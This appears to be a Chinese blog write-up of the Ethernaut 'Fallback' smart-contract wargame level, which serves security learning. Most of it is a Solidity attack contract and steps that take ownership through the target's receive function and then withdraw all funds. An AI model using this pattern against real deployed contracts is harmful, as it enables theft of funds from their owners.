---
title: "Ethernaut 01 · Fallback"
status: "published"
publishedAt: "2022-11-02T12:00:00+08:00"
summary: "回退函数会怎样影响合约的权限管理？"
category: "Ethernaut"
seriesOrder: 1
tags: ["Ethernaut", "合约安全", "回退函数", "权限管理"]
---

![文章封面](./images/photo-99506f3b46cf.webp)

不应该在回退函数中重新分配合同的所有权，转移资金的操作

攻击这个合约：

```solidity
// SPDX-License-Identifier: MIT
import "hardhat/console.sol";
pragma solidity ^0.8.0;

contract Attcak{
    address payable public _fallback;
    constructor (address payable _address) payable public{
        _fallback = _address;
    }

    function attack1() public payable{
        _fallback.call{value: msg.value}(abi.encodeWithSignature("contribute()"));

    }
    function attact2() public payable{
        _fallback.call{value: 1}("");
    }
    function attack3() public payable{
        console.log("(attact4)msg.sender is:",msg.sender);
        _fallback.call(abi.encodeWithSignature("withdraw()"));
    }
    receive() external payable{

    }
}
```

攻击过程：

1.获取题解的合约地址，部署在自己的remix中

2.通过自己的账号向里面捐献1wei

3.通过底层调用value为1，Transact过去，目的就是为了调用revice（）函数，将自己变成合约的所有者

4.变成合约的owner后，调用withdraw函数取出所有余额

![Ethernaut 01 · Fallback · 图 1](./images/figure-01.png)
